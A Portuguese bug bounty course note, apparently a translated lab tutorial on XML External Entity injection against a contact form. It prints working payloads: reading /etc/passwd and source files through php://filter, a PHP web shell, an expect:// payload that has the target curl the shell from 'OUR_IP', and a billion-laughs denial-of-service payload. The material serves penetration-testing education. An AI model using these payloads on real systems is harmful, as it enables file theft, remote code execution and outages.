---
tipo: curso
notion_id: 1c3b843c69aa81acb06ec4eee8839b0b
fonte_url: https://app.notion.com/p/1c3b843c69aa81acb06ec4eee8839b0b
titulo_original: Local File Disclosure
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Web Attacks
- Web Attacks Notes
tags_originais:
- XML External Entity (XXE) Injection
ultima_edicao_origem: '2025-03-27T17:41:10.475Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Web Attacks/Web Attacks Notes/Local File Disclosure 1c3b843c69aa81acb06ec4eee8839b0b.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: Web Attacks
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Local File Disclosure

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Web Attacks|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: XML External Entity (XXE) Injection
Página: 14

### Exploração de Vulnerabilidades de Injeção de Entidades XML (XXE): Identificação e Exploração

Quando uma aplicação web confia em dados XML não filtrados da entrada do usuário, podemos ser capazes de referenciar um documento DTD XML externo e definir novas entidades XML personalizadas. Se pudermos definir novas entidades e tê-las exibidas na página web, também deveríamos ser capazes de definir entidades externas e fazer com que elas referenciem um arquivo local, o que, quando exibido, deve mostrar o conteúdo desse arquivo no servidor back-end.

Vamos explorar como identificar potenciais vulnerabilidades XXE e como explorá-las para ler arquivos sensíveis do servidor back-end.

### Identificação

O primeiro passo para identificar potenciais vulnerabilidades XXE é encontrar páginas web que aceitem entrada XML do usuário. Podemos começar o exercício no final desta seção, que tem um Formulário de Contato:

![[99 - Anexos/GDS Defence/attachments/7c32218a-6f07-46fe-a425-326c0c501aba/Untitled.png]]

Se preencher o formulário de contato e clicar em Enviar Dados, então interceptar a requisição HTTP com Burp Suite, obtemos a seguinte requisição:

![[99 - Anexos/GDS Defence/attachments/457c52af-c050-43aa-86ed-ff607b90cf17/Untitled.png]]

Como podemos ver, o formulário parece estar enviando nossos dados em formato XML para o servidor web, tornando-o um alvo potencial para teste XXE. Suponha que a aplicação web utilize bibliotecas XML desatualizadas e não aplique filtros ou sanitização na nossa entrada XML. Nesse caso, podemos explorar esse formulário XML para ler arquivos locais.

Se enviarmos o formulário sem qualquer modificação, obtemos a seguinte resposta:

![[99 - Anexos/GDS Defence/attachments/73a8feaa-c83e-42a2-a7aa-11cf36badcf8/Untitled.png]]

Observamos que o valor do elemento `<email>` está sendo exibido de volta para nós na página. Para imprimir o conteúdo de um arquivo externo na página, devemos notar quais elementos estão sendo exibidos, de modo que saibamos quais elementos injetar. Em alguns casos, nenhum elemento pode ser exibido, o que veremos como explorar nas seções seguintes.

Por ora, sabemos que qualquer valor que colocamos no elemento `<email></email>` é exibido na resposta HTTP. Então, vamos tentar definir uma nova entidade e usá-la como uma variável no elemento `<email>` para ver se ela é substituída pelo valor que definimos. Para isso, podemos usar o que aprendemos na seção anterior sobre definição de novas entidades XML e adicionar as seguintes linhas após a primeira linha na entrada XML:

![[99 - Anexos/GDS Defence/attachments/f0a0beb6-dc91-435a-8cff-17fa633f05d9/Untitled.png]]

Nota: No nosso exemplo, a entrada XML na requisição HTTP não tinha um DTD declarado dentro dos dados XML, nem referenciado externamente, então adicionamos um novo DTD antes de definir nossa entidade. Se o DOCTYPE já estivesse declarado na requisição XML, apenas adicionaríamos o elemento ENTITY a ele.

Agora, devemos ter uma nova entidade XML chamada `company`, que podemos referenciar com `&company;`. Então, em vez de usar nosso e-mail no elemento `<email>`, vamos tentar usar `&company;` e ver se será substituído pelo valor que definimos (Inlane Freight):

![[99 - Anexos/GDS Defence/attachments/dffed3b1-0d22-4781-af68-c64ae71fa4f3/Untitled.png]]

Como podemos ver, a resposta utilizou o valor da entidade que definimos (Inlane Freight) em vez de exibir `&company;`, indicando que podemos injetar código XML. Em contraste, uma aplicação web não vulnerável exibiria `(&company;)` como um valor bruto. Isso confirma que estamos lidando com uma aplicação web vulnerável a XXE.

Nota: Algumas aplicações web podem usar o formato JSON por padrão nas requisições HTTP, mas ainda podem aceitar outros formatos, incluindo XML. Portanto, mesmo que uma aplicação web envie requisições no formato JSON, podemos tentar mudar o cabeçalho Content-Type para `application/xml` e converter os dados JSON em XML com uma ferramenta online. Se a aplicação web aceitar a requisição com dados XML, então podemos testá-la contra vulnerabilidades XXE, o que pode revelar uma vulnerabilidade XXE não antecipada.

### Leitura de Arquivos Sensíveis

Agora que podemos definir novas entidades XML internas, vamos ver se podemos definir entidades XML externas. Fazer isso é bastante semelhante ao que fizemos anteriormente, mas adicionamos a palavra-chave SYSTEM e definimos o caminho de referência externo após ela, como aprendemos na seção anterior:

Vamos agora enviar a requisição modificada e ver se o valor da nossa entidade XML externa é definido para o arquivo que referenciamos:

![[99 - Anexos/GDS Defence/attachments/c899f702-09d3-4eb0-887f-18dc97abcd32/Untitled.png]]

Observamos que realmente obtivemos o conteúdo do arquivo `/etc/passwd`, o que significa que exploramos com sucesso a vulnerabilidade XXE para ler arquivos locais. Isso nos permite ler o conteúdo de arquivos sensíveis, como arquivos de configuração que podem conter senhas ou outros arquivos sensíveis, como uma chave SSH `id_rsa` de um usuário específico, que pode nos conceder acesso ao servidor back-end. Podemos consultar o módulo de Inclusão de Arquivos / Navegação por Diretórios para ver quais ataques podem ser realizados através da divulgação de arquivos locais.

Dica: Em certas aplicações web Java, também podemos especificar um diretório em vez de um arquivo, e obter uma listagem de diretórios em vez disso, o que pode ser útil para localizar arquivos sensíveis.

### Leitura do Código Fonte

Outro benefício da divulgação de arquivos locais é a capacidade de obter o código fonte da aplicação web. Isso nos permitiria realizar um Teste de Penetração Whitebox para descobrir mais vulnerabilidades na aplicação web ou, pelo menos, revelar configurações secretas como senhas de banco de dados ou chaves de API.

Vamos ver se podemos usar o mesmo ataque para ler o código fonte do arquivo `index.php`, da seguinte forma:

![[99 - Anexos/GDS Defence/attachments/8e2bf451-a031-458a-840e-61f4168e57a2/Untitled.png]]

Como podemos ver, isso não funcionou, pois não obtivemos nenhum conteúdo. Isso aconteceu porque o arquivo que estamos referenciando não está em um formato XML adequado, então falha em ser referenciado como uma entidade XML externa. Se um arquivo contiver alguns dos caracteres especiais de XML (por exemplo, `</>`, `&`), isso quebrará a referência de entidade externa e não será usado para a referência. Além disso, não podemos ler dados binários, pois também não estariam de acordo com o formato XML.

Felizmente, o PHP fornece filtros de wrapper que nos permitem codificar em base64 certos recursos "incluindo arquivos", caso em que a saída base64 final não deve quebrar o formato XML. Para isso, em vez de usar `file://` como nossa referência, usaremos o wrapper `php://filter/`. Com esse filtro, podemos especificar o codificador `convert.base64-encode` como nosso filtro e, em seguida, adicionar um recurso de entrada (por exemplo, `resource=index.php`), da seguinte forma:

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
```

Com isso, podemos enviar nossa requisição, e obteremos a string base64 codificada do arquivo `index.php`:

![[99 - Anexos/GDS Defence/attachments/63acbbe2-12a8-4488-8a6e-b5130c3b23e2/Untitled.png]]

Podemos selecionar a string base64, clicar na aba Inspector do Burp (no painel direito), e ela mostrará o arquivo decodificado. Para mais informações sobre filtros PHP, você pode consultar o módulo de Inclusão de Arquivos / Navegação por Diretórios.

Esse truque só funciona com aplicações web PHP. A próxima seção discutirá um método mais avançado para leitura de código fonte, que deve funcionar com qualquer framework web.

### Execução Remota de Código com XXE

Além de ler arquivos locais, podemos ser capazes de obter execução de código no servidor remoto. O método mais simples seria procurar por chaves SSH ou tentar utilizar um truque de roubo de hash em aplicações web baseadas em Windows, fazendo uma chamada para nosso servidor. Se esses métodos não funcionarem, ainda podemos tentar executar comandos em aplicações web baseadas em PHP através do filtro `PHP://expect`, embora isso exija que o módulo PHP expect esteja instalado e ativado.

Se o XXE imprimir diretamente sua saída 'como mostrado nesta seção', então podemos executar comandos básicos como `expect://id`, e a página deve imprimir a saída do comando. No entanto, se não tivermos acesso à saída, ou precisarmos executar um comando mais complicado (por exemplo, um shell reverso), a sintaxe XML pode quebrar e o comando pode não ser executado.

O método mais eficiente para transformar XXE em RCE é buscar um shell web de nosso servidor e escrevê-lo na aplicação web, para que possamos interagir com ele e executar comandos. Para fazer isso, podemos começar escrevendo um shell PHP básico e iniciando um servidor web Python, da seguinte forma:

**Divulgação de Arquivos Locais**

```bash
Gabriel D@htb[/htb]$ echo '<?php system($_REQUEST["cmd"]);?>' > shell.php
Gabriel D@htb[/htb]$ sudo python3 -m http.server 80
```

Agora, podemos usar o seguinte código XML para executar um comando `curl` que baixa nosso shell web no servidor remoto:

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "expect://curl$IFS-O$IFS'OUR_IP/shell.php'">
]>
<root>
<name></name>
<tel></tel>
<email>&company;</email>
<message></message>
</root>
```

Nota: Substituímos todos os espaços no código XML acima por `$IFS`, para evitar quebrar a sintaxe XML. Além disso, muitos outros caracteres como `|`, `>`, e `{` podem quebrar o código, então devemos evitar usá-los.

Uma vez que enviarmos a requisição, devemos receber uma requisição em nossa máquina para o arquivo `shell.php`, após o qual podemos interagir com o shell web no servidor remoto para execução de código.

Nota: O módulo `expect` não está ativado/instalado por padrão em servidores PHP modernos, então esse ataque pode não funcionar sempre. Por isso, XXE é geralmente usado para divulgar arquivos locais e código fonte, o que pode revelar vulnerabilidades adicionais ou maneiras de obter execução de código.

### Outros Ataques XXE

Outro ataque comum frequentemente realizado através de vulnerabilidades XXE é a exploração de SSRF, que é usada para enumerar portas locais abertas e acessar suas páginas, entre outras páginas web restritas, através da vulnerabilidade XXE. O módulo de Ataques do Lado do Servidor cobre SSRF detalhadamente, e as mesmas técnicas podem ser usadas com ataques XXE.

Finalmente, um uso comum dos ataques XXE é causar uma negação de serviço (DOS) ao servidor web de hospedagem, com o seguinte payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY a0 "DOS" >
  <!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;">
  <!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;">
  <!ENTITY a3 "&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;">
  <!ENTITY a4 "&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;">
  <!ENTITY a5 "&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;&a4;">
  <!ENTITY a6 "&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;&a5;">
  <!ENTITY a7 "&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;&a6;">
  <!ENTITY a8 "&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;&a7;">
  <!ENTITY a9 "&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;&a8;">
  <!ENTITY a10 "&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;&a9;">
]>
<root>
<name></name>
<tel></tel>
<email>&a10;</email>
<message></message>
</root>
```

Este payload define a entidade `a0` como `DOS`, referencia-a em `a1` várias vezes, referencia `a1` em `a2`, e assim por diante até que a memória do servidor back-end se esgote devido aos loops de auto-referência. No entanto, esse ataque não funciona mais com servidores web modernos (por exemplo, Apache), pois eles protegem contra auto-referência de entidades. Experimente contra este exercício e veja se funciona.
